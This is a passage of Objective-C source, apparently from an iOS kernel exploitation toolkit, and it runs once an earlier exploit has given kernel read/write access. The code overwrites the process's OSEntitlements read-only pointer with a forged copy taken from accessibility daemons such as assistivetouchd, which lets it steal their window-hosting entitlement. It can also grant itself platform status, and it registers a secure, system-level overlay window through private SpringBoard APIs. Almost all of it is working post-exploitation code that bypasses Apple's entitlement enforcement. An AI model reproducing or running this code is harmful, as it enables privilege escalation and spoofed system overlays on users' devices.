                name, pidNumber.intValue,
                [probe[@"has_osentitlements"] boolValue],
                [probe[@"has_hosting_key"] boolValue], rc, err,
                probe[@"H"] ?: @"-", probe[@"R"] ?: @"-");
        }
    }
    result[@"donor_probes"] = donorProbes;
    KREHostedEmit(log, @"=== Entitlement probe end ===");
    return result;
}

// ---------------------------------------------------------------------------
// Borrow entitlements (OSEntitlements->readOnly redirect)
// ---------------------------------------------------------------------------

static BOOL gKREHOEntitlementsPatched = NO;
static KREHOPointer gKREHOSelfH;
static uint64_t gKREHOSelfOriginalHReadOnlyRaw = 0;
static KREHOSelfEntitlements gKREHOSelfEntitlements;
static void *gKREHOFakeReadOnlyBuffer = NULL;
static size_t gKREHOFakeReadOnlyBufferSize = 0x4000;
static uint64_t gKREHOFakeReadOnlyAlias = 0;
static uint64_t gKREHOFakeReadOnlyPhysical = 0;
static NSString *gKREHODonorName = nil;
static NSNumber *gKREHODonorPID = nil;
static NSString *gKREHOOriginalXML = nil;
static NSString *gKREHOPatchedXML = nil;

static NSDictionary<NSString *, id> *KREHOBuildDonorList(
    NSString *requestedDonor, NSMutableArray<NSString *> *namesOut) {
    NSString *listError = nil;
    NSArray<NSDictionary<NSString *, id> *> *processes =
        KRESnapshotProcesses(&listError);
    if (!processes) return @{@"error": listError ?: @"process list failed"};
    NSMutableDictionary<NSString *, NSDictionary *> *byName =
        [NSMutableDictionary dictionary];
    for (NSDictionary *process in processes) {
        NSString *name = process[@"name"];
        if (!name.length) continue;
        if (!byName[name]) byName[name] = process;
    }
    NSMutableArray<NSString *> *candidates = [NSMutableArray array];
    if (requestedDonor.length) {
        if (byName[requestedDonor]) [candidates addObject:requestedDonor];
    }
    NSArray<NSString *> *preferred = @[
        @"assistivetouchd", @"AccessibilityUIServer", @"axassetsd",
        @"SpringBoard", @"backboardd", @"Preferences",
        @"assistivecontrolsd", @"VoiceOver", @"SwitchControl",
    ];
    for (NSString *name in preferred) {
        if (byName[name] && ![candidates containsObject:name])
            [candidates addObject:name];
    }
    for (NSString *name in byName) {
        NSString *lower = name.lowercaseString;
        if ([lower containsString:@"accessib"] ||
            [lower containsString:@"assistive"] ||
            [lower hasPrefix:@"ax"] || [lower containsString:@"axassets"]) {
            if (![candidates containsObject:name]) [candidates addObject:name];
        }
    }
    if (namesOut) [namesOut addObjectsFromArray:candidates];
    return @{@"candidates": candidates, @"processes": byName};
}

NSDictionary<NSString *, id> *KREBorrowEntitlements(NSString *donorName,
                                                    KRELogBlock log,
                                                    NSString **error) {
    if (error) *error = nil;
    KREHostedEmit(log, @"=== Borrow entitlements begin (pid=%d) ===",
                  getpid());
    KREHOCSBlobInfo selfBlob;
    KREHOChain selfChain;
    NSString *probeError = nil;
    memset(&selfBlob, 0, sizeof(selfBlob));
    memset(&selfChain, 0, sizeof(selfChain));
    NSDictionary *selfProbe = KREHOProbeSelf(log, NO, &selfBlob, &selfChain,
                                             &probeError);
    if (!selfProbe || !selfBlob.entitlements.valid) {
        NSString *message = probeError ?:
            @"this process has no OSEntitlements object (cs_blob entitlements missing)";
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return nil;
    }
    KREHOSelfEntitlements selfEnts = selfBlob.entitlements;
    KREHostedEmit(log,
        @"self H=%@ R=%@ cs_blob_entitlements_field=+0x%x",
        KREHOHex(selfEnts.H.canonical), KREHOHex(selfEnts.R.canonical),
        selfBlob.csbEntitlementsFieldOffset);

    // Capture current self csops XML for before/after comparison.
    int xmlRC = 0, xmlErrno = 0;
    NSString *beforeXML = KREHOCSOPSEntitlementsXML(getpid(), &xmlRC, &xmlErrno);
    gKREHOOriginalXML = beforeXML ?: @"";

    NSMutableArray<NSString *> *candidateNames = [NSMutableArray array];
    NSDictionary *donorList = KREHOBuildDonorList(donorName, candidateNames);
    NSDictionary *byName = donorList[@"processes"];
    if (![byName isKindOfClass:NSDictionary.class]) {
        NSString *message = donorList[@"error"] ?: @"process list failed";
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return nil;
    }

    NSMutableArray<NSDictionary *> *probed = [NSMutableArray array];
    NSDictionary *chosen = nil;
    KREHOSelfEntitlements donorEnts;
    memset(&donorEnts, 0, sizeof(donorEnts));
    NSString *chosenName = nil;
    NSNumber *chosenPid = nil;

    for (NSString *name in candidateNames) {
        NSDictionary *process = byName[name];
        if (!process) continue;
        NSNumber *pidNumber = process[@"pid"];
        uint64_t procCanonical = 0, procAccess = 0;
        NSString *procHex = process[@"proc"];
        if ([procHex isKindOfClass:NSString.class]) {
            KREHOPointer procPtr;
            if (KREHODecodePointer(KREHOReadHexUInt64(procHex), &procPtr)) {
                procCanonical = procPtr.canonical;
                procAccess = procPtr.access;
            }
        }
        KREHOCSBlobInfo donorBlob;
        memset(&donorBlob, 0, sizeof(donorBlob));
        NSDictionary *probe = KREHOProbePID(name, pidNumber.intValue,
                                            procCanonical, procAccess,
                                            log, NO, &donorBlob, NULL);
        BOOL hasKey = [probe[@"has_hosting_key"] boolValue];
        int rc = 0, err = 0;
        NSString *xml = KREHOCSOPSEntitlementsXML(pidNumber.intValue, &rc, &err);
        BOOL xmlHasKey = [xml containsString:KREHOWindowHostingEntitlement];
        NSMutableDictionary *entry = [probe mutableCopy] ?:
            [NSMutableDictionary dictionary];
        entry[@"csops_rc"] = @(rc);
        entry[@"csops_errno"] = @(err);
        entry[@"csops_has_hosting_key"] = @(xmlHasKey);
        [probed addObject:entry];
        KREHostedEmit(log,
            @"donor %@ pid=%d: hasKey=%d csopsKey=%d hasH=%d H=%@ R=%@",
            name, pidNumber.intValue, hasKey, xmlHasKey,
            [probe[@"has_osentitlements"] boolValue], probe[@"H"] ?: @"-",
            probe[@"R"] ?: @"-");
        if (hasKey && donorBlob.entitlements.valid) {
            chosen = probe;
            donorEnts = donorBlob.entitlements;
            chosenName = name;
            chosenPid = pidNumber;
            break;
        }
    }
    if (!chosen) {
        NSString *message = [NSString stringWithFormat:
            @"no running donor with '%@' entitlement found (probed: %@). Enable AssistiveTouch so assistivetouchd runs, or pass a donor name explicitly.",
            KREHOWindowHostingEntitlement,
            candidateNames.count ? [candidateNames componentsJoinedByString:@", "] : @"none"];
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return @{@"success": @NO, @"error": message, @"probed": probed};
    }
    KREHostedEmit(log,
        @"chosen donor %@ pid=%@ H=%@ R=%@",
        chosenName, chosenPid, KREHOHex(donorEnts.H.canonical),
        KREHOHex(donorEnts.R.canonical));

    // Read the donor ReadOnly object (0xF0 bytes).
    uint8_t donorRBytes[KREHOReadOnlySize];
    if (!KREHORead(donorEnts.R.access, donorRBytes, sizeof(donorRBytes))) {
        NSString *message = @"donor OSEntitlementsReadOnly read failed";
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return nil;
    }

    // Read our current ReadOnly owner raw value so the back-reference keeps
    // the same top-byte/PAC representation as AMFI expects.
    uint8_t selfRHead[8] = {0};
    BOOL haveSelfHead = KREHORead(selfEnts.R.access, selfRHead, sizeof(selfRHead));
    uint64_t selfOwnerRaw = haveSelfHead ? *(uint64_t *)selfRHead : 0;
    uint64_t fakeOwner = (selfOwnerRaw & ~0x3ffffffffffULL) |
        (selfEnts.H.canonical & 0x3ffffffffffULL);

    // Allocate a page-aligned user buffer; the physical page is exposed at a
    // kernel physical-aperture VA that AMFI can dereference directly.
    void *buffer = mmap(NULL, gKREHOFakeReadOnlyBufferSize,
                        PROT_READ | PROT_WRITE, MAP_PRIVATE | MAP_ANON, -1, 0);
    if (buffer == MAP_FAILED) {
        NSString *message = [NSString stringWithFormat:
            @"mmap fake ReadOnly buffer failed (errno %d)", errno];
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return nil;
    }
    memset(buffer, 0, gKREHOFakeReadOnlyBufferSize);
    memcpy(buffer, donorRBytes, sizeof(donorRBytes));
    *(uint64_t *)buffer = fakeOwner;

    uint64_t alias = 0, physical = 0;
    NSString *aliasError = nil;
    if (!KREPMApertureAliasForUserAddress(getpid(), (uint64_t)(uintptr_t)buffer,
                                          &alias, &physical, &aliasError)) {
        munmap(buffer, gKREHOFakeReadOnlyBufferSize);
        NSString *message = [NSString stringWithFormat:
            @"aperture alias for fake ReadOnly failed: %@",
            aliasError ?: @"unknown"];
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return nil;
    }
    // Verify the kernel aperture alias reads back our fake object.
    uint8_t verify[KREHOReadOnlySize];
    if (!KREHORead(alias, verify, sizeof(verify)) ||
        memcmp(verify, buffer, sizeof(verify)) != 0) {
        munmap(buffer, gKREHOFakeReadOnlyBufferSize);
        NSString *message = @"aperture alias readback mismatch";
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return nil;
    }
    KREHostedEmit(log,
        @"fake ReadOnly: user=%p pa=0x%llx apertureAlias=0x%llx size=0x%zx owner=0x%llx (selfH=0x%llx)",
        buffer, physical, alias, sizeof(donorRBytes), fakeOwner,
        selfEnts.H.canonical);

    // Patch H+0x10 (OSEntitlements::readOnly) to the aperture alias.
    uint64_t fieldAddress = selfEnts.H.access + 0x10;
    uint64_t originalRaw = 0;
    if (!KREHORead64Raw(fieldAddress, &originalRaw)) {
        munmap(buffer, gKREHOFakeReadOnlyBufferSize);
        NSString *message = @"read of H+0x10 before patch failed";
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return nil;
    }
    uint64_t aliasValue = alias;
    if (krw_kwritebuf(fieldAddress, &aliasValue, sizeof(aliasValue)) !=
        KRWStatusOK) {
        munmap(buffer, gKREHOFakeReadOnlyBufferSize);
        NSString *message = [NSString stringWithFormat:
            @"write of H+0x10 failed: %@", krw_last_error()];
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return nil;
    }
    uint64_t readback = 0;
    if (!KREHORead64Raw(fieldAddress, &readback) || readback != aliasValue) {
        munmap(buffer, gKREHOFakeReadOnlyBufferSize);
        NSString *message = [NSString stringWithFormat:
            @"H+0x10 readback mismatch (got 0x%llx expected 0x%llx)",
            readback, aliasValue];
        if (error) *error = message;
        KREHostedEmit(log, @"borrow failed: %@", message);
        return nil;
    }

    gKREHOSelfH = selfEnts.H;
    gKREHOSelfEntitlements = selfEnts;
    gKREHOSelfOriginalHReadOnlyRaw = originalRaw;
    gKREHOFakeReadOnlyBuffer = buffer;
    gKREHOFakeReadOnlyAlias = alias;
    gKREHOFakeReadOnlyPhysical = physical;
    gKREHODonorName = [chosenName copy];
    gKREHODonorPID = chosenPid;
    gKREHOEntitlementsPatched = YES;

    // Verify via csops: XML should now reflect the donor's entitlements.
    int afterRC = 0, afterErrno = 0;
    NSString *afterXML = KREHOCSOPSEntitlementsXML(getpid(), &afterRC, &afterErrno);
    gKREHOPatchedXML = afterXML ?: @"";
    BOOL xmlHasKey = [afterXML containsString:KREHOWindowHostingEntitlement];
    KREHostedEmit(log,
        @"patched H+0x10: 0x%llx -> 0x%llx; csops after rc=%d errno=%d xml_len=%lu hostingKey=%d",
        originalRaw, alias, afterRC, afterErrno,
        (unsigned long)afterXML.length, xmlHasKey);
    if (afterXML.length) {
        KREHostedEmit(log, @"csops XML after patch: %@",
            [afterXML substringToIndex:MIN((NSUInteger)800, afterXML.length)]);
    }
    if (error && !xmlHasKey) {
        *error = @"csops XML does not contain the window-hosting entitlement after patch";
    }
    return @{
        @"success": @(xmlHasKey),
        @"xml_has_hosting_key": @(xmlHasKey),
        @"donor": chosenName ?: @"",
        @"donor_pid": chosenPid ?: @0,
        @"donor_probed": probed,
        @"self_H": KREHOHex(selfEnts.H.canonical),
        @"self_R": KREHOHex(selfEnts.R.canonical),
        @"original_readonly_raw": KREHOHex(originalRaw),
        @"fake_readonly_alias": KREHOHex(alias),
        @"fake_readonly_physical": KREHOHex(physical),
        @"fake_readonly_owner": KREHOHex(fakeOwner),
        @"csops_before": gKREHOOriginalXML ?: @"",
        @"csops_after": afterXML ?: @"",
        @"error": xmlHasKey ? @"" : @"csops XML does not contain the window-hosting entitlement after patch",
    };
}

static uint64_t KREHOReadHexUInt64(NSString *text) {
    if (!text.length) return 0;
    const char *utf8 = text.UTF8String;
    if (!utf8) return 0;
    return strtoull(utf8, NULL, 16);
}

BOOL KRERestoreEntitlements(KRELogBlock log, NSString **error) {
    if (error) *error = nil;
    if (!gKREHOEntitlementsPatched) return YES;
    if (!krw_is_ready()) {
        NSString *message = @"KRW is not initialized; cannot restore entitlements";
        if (error) *error = message;
        KREHostedEmit(log, @"restore failed: %@", message);
        return NO;
    }
    uint64_t fieldAddress = gKREHOSelfH.access + 0x10;
    uint64_t original = gKREHOSelfOriginalHReadOnlyRaw;
    if (krw_kwritebuf(fieldAddress, &original, sizeof(original)) !=
        KRWStatusOK) {
        NSString *message = [NSString stringWithFormat:
            @"restore H+0x10 write failed: %@", krw_last_error()];
        if (error) *error = message;
        KREHostedEmit(log, @"restore failed: %@", message);
        return NO;
    }
    uint64_t readback = 0;
    if (!KREHORead64Raw(fieldAddress, &readback) || readback != original) {
        NSString *message = @"restore H+0x10 readback mismatch";
        if (error) *error = message;
        KREHostedEmit(log, @"restore failed: %@", message);
        return NO;
    }
    gKREHOEntitlementsPatched = NO;
    if (gKREHOFakeReadOnlyBuffer) {
        munmap(gKREHOFakeReadOnlyBuffer, gKREHOFakeReadOnlyBufferSize);
        gKREHOFakeReadOnlyBuffer = NULL;
    }
    gKREHOFakeReadOnlyAlias = 0;
    KREHostedEmit(log,
        @"restored H+0x10 to 0x%llx (entitlements back to original)",
        original);
    return YES;
}

// ---------------------------------------------------------------------------
// Hosted overlay window (main thread)
// ---------------------------------------------------------------------------

@interface KRWHostedWindow : UIWindow
@end

@implementation KRWHostedWindow
+ (BOOL)_isSystemWindow { return YES; }
- (BOOL)_isWindowServerHostingManaged { return NO; }
- (BOOL)_ignoresHitTest { return YES; }
- (BOOL)_isSecure { return YES; }
- (BOOL)_shouldCreateContextAsSecure { return YES; }
@end

static KRWHostedWindow *gKREHostedWindow = nil;
static id gKREHostingController = nil;
static NSTimer *gKREHostedTimer = nil;
static UILabel *gKREHostedLabel = nil;
static UIView *gKREHostedPanel = nil;
static unsigned int gKREHostedContextID = 0;
static double gKREHostedLevel = 10000010.0;
static int gKREHostedTicks = 0;
static BOOL gKREHostedVisible = NO;
static KRELogBlock gKREHostedLogger = nil;

static void KREHostedTick(NSTimer *timer) {
    (void)timer;
    gKREHostedTicks++;
    if (gKREHostedLabel) {
        gKREHostedLabel.text = [NSString stringWithFormat:
            @"KRW HOSTED OVERLAY\n#%d  ctx=%u", gKREHostedTicks,
            gKREHostedContextID];
    }
    if (gKREHostedTicks <= 5 || (gKREHostedTicks % 10) == 0) {
        KREHostedEmit(gKREHostedLogger,
            @"hosted tick #%d window=%p hidden=%d contextId=%u",
            gKREHostedTicks, gKREHostedWindow,
            gKREHostedWindow ? (int)gKREHostedWindow.hidden : -1,
            gKREHostedContextID);
    }
}

static UIScene *KREHostedActiveScene(void) {
    UIApplication *app = UIApplication.sharedApplication;
    UIScene *fallback = nil;
    for (UIScene *scene in app.connectedScenes) {
        if (scene.activationState == UISceneActivationStateForegroundActive)
            return scene;
        if (!fallback) fallback = scene;
    }
    return fallback;
}

static BOOL KREHostedShowOnMain(KRELogBlock log, NSString **error) {
    if (!NSThread.isMainThread) {
        __block BOOL ok = NO;
        __block NSString *blockError = nil;
        dispatch_sync(dispatch_get_main_queue(), ^{
            NSString *innerError = nil;
            ok = KREHostedShowOnMain(log, &innerError);
            blockError = innerError;
        });
        if (!ok && error) *error = blockError;
        return ok;
    }
    gKREHostedLogger = log;
    if (gKREHostedVisible && gKREHostedWindow) {
        gKREHostedWindow.hidden = NO;
        KREHostedEmit(log, @"hosted window already visible (window=%p contextId=%u)",
                      gKREHostedWindow, gKREHostedContextID);
        return YES;
    }

    // SBSAccessibilityWindowHostingController lives in SpringBoardServices.
    void *handle = dlopen("/System/Library/PrivateFrameworks/SpringBoardServices.framework/SpringBoardServices", RTLD_NOW);
    KREHostedEmit(log, @"dlopen SpringBoardServices handle=%p err=%s", handle,
                  handle ? "none" : dlerror());
    Class hostingClass = objc_getClass("SBSAccessibilityWindowHostingController");
    if (!hostingClass) hostingClass = NSClassFromString(@"SBSAccessibilityWindowHostingController");
    KREHostedEmit(log, @"SBSAccessibilityWindowHostingController class=%p",
                  hostingClass);
    if (!hostingClass) {
        if (error) *error = @"SBSAccessibilityWindowHostingController class not found";
        return NO;
    }

    CGRect screen = UIScreen.mainScreen.bounds;
    UIScene *scene = KREHostedActiveScene();
    KRWHostedWindow *window = nil;
    if ([scene isKindOfClass:UIWindowScene.class]) {
        window = [[KRWHostedWindow alloc] initWithWindowScene:(UIWindowScene *)scene];
    }
    if (!window) window = [[KRWHostedWindow alloc] initWithFrame:screen];
    window.frame = screen;
    window.backgroundColor = [UIColor clearColor];
    window.windowLevel = gKREHostedLevel;
    window.hidden = NO;
    window.userInteractionEnabled = YES;

    UIViewController *root = [[UIViewController alloc] init];
    root.view.frame = screen;
    root.view.backgroundColor = [UIColor clearColor];
    root.view.userInteractionEnabled = NO;

    CGFloat panelWidth = 300.0;
    CGFloat panelHeight = 92.0;
    CGFloat panelX = MAX(12.0, screen.size.width - panelWidth - 12.0);
    CGFloat panelY = 150.0;
    UIView *panel = [[UIView alloc] initWithFrame:
        CGRectMake(panelX, panelY, panelWidth, panelHeight)];
    panel.backgroundColor = [UIColor colorWithRed:0.05 green:0.08 blue:0.05
                                           alpha:0.78];
    panel.layer.cornerRadius = 12.0;
    panel.layer.borderWidth = 2.0;
    panel.layer.borderColor = [UIColor colorWithRed:0.25 green:1.0 blue:0.35
                                             alpha:0.95].CGColor;
    panel.userInteractionEnabled = NO;
    UILabel *label = [[UILabel alloc] initWithFrame:
        CGRectInset(panel.bounds, 8.0, 6.0)];
    label.autoresizingMask = UIViewAutoresizingFlexibleWidth |
        UIViewAutoresizingFlexibleHeight;
    label.numberOfLines = 2;
    label.textAlignment = NSTextAlignmentCenter;
    label.textColor = [UIColor colorWithRed:0.75 green:1.0 blue:0.80 alpha:1.0];
    label.font = [UIFont monospacedSystemFontOfSize:14.0
                                             weight:UIFontWeightBold];
    label.adjustsFontSizeToFitWidth = YES;
    label.minimumScaleFactor = 0.5;
    label.text = [NSString stringWithFormat:@"KRW HOSTED OVERLAY\n#%d  ctx=0",
                  gKREHostedTicks];
    [panel addSubview:label];
    [root.view addSubview:panel];
    window.rootViewController = root;
    [window makeKeyAndVisible];

    unsigned int contextID = 0;
    SEL contextSel = NSSelectorFromString(@"_contextId");
    if ([window respondsToSelector:contextSel]) {
        NSMethodSignature *signature = [window methodSignatureForSelector:contextSel];
        if (signature) {
            NSInvocation *invocation = [NSInvocation invocationWithMethodSignature:signature];
            invocation.target = window;
            invocation.selector = contextSel;
            [invocation invoke];
            if (signature.methodReturnLength == sizeof(unsigned int)) {
                [invocation getReturnValue:&contextID];
            }
        }
    } else {
        @try {
            contextID = [[window valueForKey:@"_contextId"] unsignedIntValue];
        } @catch (__unused NSException *exception) {
            contextID = 0;
        }
    }
    gKREHostedContextID = contextID;
    gKREHostedWindow = window;
    gKREHostedLabel = label;
    gKREHostedPanel = panel;
    gKREHostedVisible = YES;
    KREHostedEmit(log,
        @"KRWHostedWindow created: window=%p frame={{%.0f,%.0f},{%.0f,%.0f}} level=%.0f contextId=%u scene=%p",
        window, screen.origin.x, screen.origin.y, screen.size.width,
        screen.size.height, window.windowLevel, contextID, scene);

    id controller = [[hostingClass alloc] init];
    gKREHostingController = controller;
    SEL registerSel = NSSelectorFromString(@"registerWindowWithContextID:atLevel:");
    BOOL invoked = NO;
    if (controller && [controller respondsToSelector:registerSel]) {
        NSMethodSignature *signature = [NSMethodSignature signatureWithObjCTypes:"v@:Id"];
        if (signature) {
            NSInvocation *invocation = [NSInvocation invocationWithMethodSignature:signature];
            invocation.target = controller;
            invocation.selector = registerSel;
            unsigned int argumentContextID = contextID;
            double argumentLevel = window.windowLevel;
            [invocation setArgument:&argumentContextID atIndex:2];
            [invocation setArgument:&argumentLevel atIndex:3];
            [invocation invoke];
            invoked = YES;
        }
    }
    KREHostedEmit(log,
        @"registerWindowWithContextID:atLevel: controller=%p contextId=%u level=%.0f invoked=%d",
        controller, contextID, window.windowLevel, invoked);

    if (!gKREHostedTimer) {
        gKREHostedTimer = [NSTimer timerWithTimeInterval:1.0 repeats:YES
                                                   block:^(NSTimer *timer) {
            KREHostedTick(timer);
        }];
        [[NSRunLoop mainRunLoop] addTimer:gKREHostedTimer
                                   forMode:NSRunLoopCommonModes];
    }

    if (!invoked || contextID == 0) {
        NSString *message = !invoked ?
            @"SBSAccessibilityWindowHostingController registration unavailable" :
            @"UIWindow _contextId returned 0";
        if (error) *error = message;
        KREHostedEmit(log, @"hosted window registration incomplete: %@",
                      message);
        return NO;
    }
    return YES;
}

static void KREHostedStopOnMain(void) {
    if (!NSThread.isMainThread) {
        dispatch_async(dispatch_get_main_queue(), ^{
            KREHostedStopOnMain();
        });
        return;
    }
    if (gKREHostedTimer) {
        [gKREHostedTimer invalidate];
        gKREHostedTimer = nil;
    }
    if (gKREHostingController && gKREHostedContextID != 0) {
        SEL unregisterSel = NSSelectorFromString(@"unregisterWindowWithContextID:");
        if ([gKREHostingController respondsToSelector:unregisterSel]) {
            NSMethodSignature *signature = [gKREHostingController
                methodSignatureForSelector:unregisterSel];
            if (signature) {
                NSInvocation *invocation = [NSInvocation
                    invocationWithMethodSignature:signature];
                invocation.target = gKREHostingController;
                invocation.selector = unregisterSel;
                unsigned int contextID = gKREHostedContextID;
                [invocation setArgument:&contextID atIndex:2];
                [invocation invoke];
                KREHostedEmit(gKREHostedLogger,
                    @"unregisterWindowWithContextID:%u invoked", contextID);
            }
        }
    }
    if (gKREHostedWindow) {
        gKREHostedWindow.hidden = YES;
    }
    gKREHostingController = nil;
    gKREHostedWindow = nil;
    gKREHostedLabel = nil;
    gKREHostedPanel = nil;
    gKREHostedVisible = NO;
    gKREHostedContextID = 0;
    KREHostedEmit(gKREHostedLogger, @"hosted window stopped");
}

void KREHostedOverlayStop(void) {
    KREHostedStopOnMain();
}

NSDictionary<NSString *, id> *KREHostedOverlayStatus(void) {
    int rc = 0, err = 0;
    NSString *xml = KREHOCSOPSEntitlementsXML(getpid(), &rc, &err);
    return @{
        @"entitlements_patched": @(gKREHOEntitlementsPatched),
        @"donor": gKREHODonorName ?: @"",
        @"donor_pid": gKREHODonorPID ?: @0,
        @"self_H": gKREHOSelfH.canonical ?
            KREHOHex(gKREHOSelfH.canonical) : @"",
        @"fake_readonly_alias": gKREHOFakeReadOnlyAlias ?
            KREHOHex(gKREHOFakeReadOnlyAlias) : @"",
        @"hosted_visible": @(gKREHostedVisible),
        @"hosted_window": gKREHostedWindow ?
            [NSString stringWithFormat:@"%p", gKREHostedWindow] : @"",
        @"hosted_context_id": @(gKREHostedContextID),
        @"hosted_window_level": @(gKREHostedLevel),
        @"hosted_ticks": @(gKREHostedTicks),
        @"csops_rc": @(rc),
        @"csops_errno": @(err),
        @"csops_has_hosting_key":
            @([xml containsString:KREHOWindowHostingEntitlement]),
        @"csops_xml": xml ?: @"",
    };
}

void KREHostedOverlayShutdown(void) {
    if (gKREHOEntitlementsPatched) {
        KRERestoreEntitlements(gKREHostedLogger, NULL);
    }
    KREHostedStopOnMain();
}

// ---------------------------------------------------------------------------
// Full test orchestration (background caller, main-thread UI registration)
// ---------------------------------------------------------------------------

NSDictionary<NSString *, id> *KREHostedOverlayTest(BOOL borrowEntitlements,
                                                   NSString *donorName,
                                                   BOOL grantPlatform,
                                                   KRELogBlock log,
                                                   NSString **error) {
    if (error) *error = nil;
    if (!krw_is_ready()) {
        NSString *message = @"KRW is not initialized; run the exploit first";
        if (error) *error = message;
        KREHostedEmit(log, @"hosted overlay refused: %@", message);
        return nil;
    }
    if (RCDemoCurrentTarget() != RCDemoTargetDuo ||
        RCDemoCurrentLayout() == NULL) {
        NSString *message = @"Duo layout is not resolved; run Exploit first";
        if (error) *error = message;
        KREHostedEmit(log, @"hosted overlay refused: %@", message);
        return nil;
    }
    KREHostedEmit(log,
        @"=== Hosted overlay test begin (borrow=%d donor=%@ grant_platform=%d) ===",
        borrowEntitlements, donorName.length ? donorName : @"(auto)",
        grantPlatform);

    NSMutableDictionary *result = [NSMutableDictionary dictionary];
    if (grantPlatform) {
        NSString *platformError = nil;
        BOOL granted = KREGrantPlatformToSelf(log, &platformError);
        result[@"platform_granted"] = @(granted);
        if (!granted) {
            KREHostedEmit(log, @"P_PLATFORM grant failed: %@",
                          platformError ?: @"unknown");
        }
    } else {
        result[@"platform_granted"] = @NO;
    }

    BOOL borrowOK = YES;
    NSString *borrowError = nil;
    if (borrowEntitlements) {
        NSDictionary *borrow = KREBorrowEntitlements(donorName, log, &borrowError);
        if ([borrow isKindOfClass:NSDictionary.class]) {
            result[@"borrow"] = borrow;
            borrowOK = [borrow[@"success"] boolValue];
        } else {
            borrowOK = NO;
        }
        if (!borrow || !borrowOK) {
            KREHostedEmit(log, @"entitlement borrow failed: %@",
                          borrowError ?: @"unknown");
        }
    } else {
        KREHostedEmit(log, @"entitlement borrow skipped by request");
    }

    NSString *showError = nil;
    BOOL shown = KREHostedShowOnMain(log, &showError);
    result[@"window_shown"] = @(shown);
    result[@"window_context_id"] = @(gKREHostedContextID);
    result[@"window_level"] = @(gKREHostedLevel);
    if (showError) result[@"window_error"] = showError;
    if (!shown) {
        KREHostedEmit(log, @"hosted window failed: %@", showError ?: @"unknown");
        if (error) *error = showError ?: @"hosted window failed";
    }

    int rc = 0, err = 0;
    NSString *xml = KREHOCSOPSEntitlementsXML(getpid(), &rc, &err);
    result[@"csops_rc"] = @(rc);
    result[@"csops_errno"] = @(err);
    result[@"csops_has_hosting_key"] =
        @([xml containsString:KREHOWindowHostingEntitlement]);
    result[@"csops_xml_after"] = xml ?: @"";
    result[@"entitlements_patched"] = @(gKREHOEntitlementsPatched);
    result[@"success"] = @(shown && (borrowOK || !borrowEntitlements));
    result[@"borrow_ok"] = @(borrowOK);
    if (borrowError) result[@"borrow_error"] = borrowError;
    KREHostedEmit(log,
        @"=== Hosted overlay test end: shown=%d borrowOK=%d patched=%d contextId=%u csopsKey=%d ===",
        shown, borrowOK, gKREHOEntitlementsPatched, gKREHostedContextID,
        [result[@"csops_has_hosting_key"] boolValue]);
    return result;
}
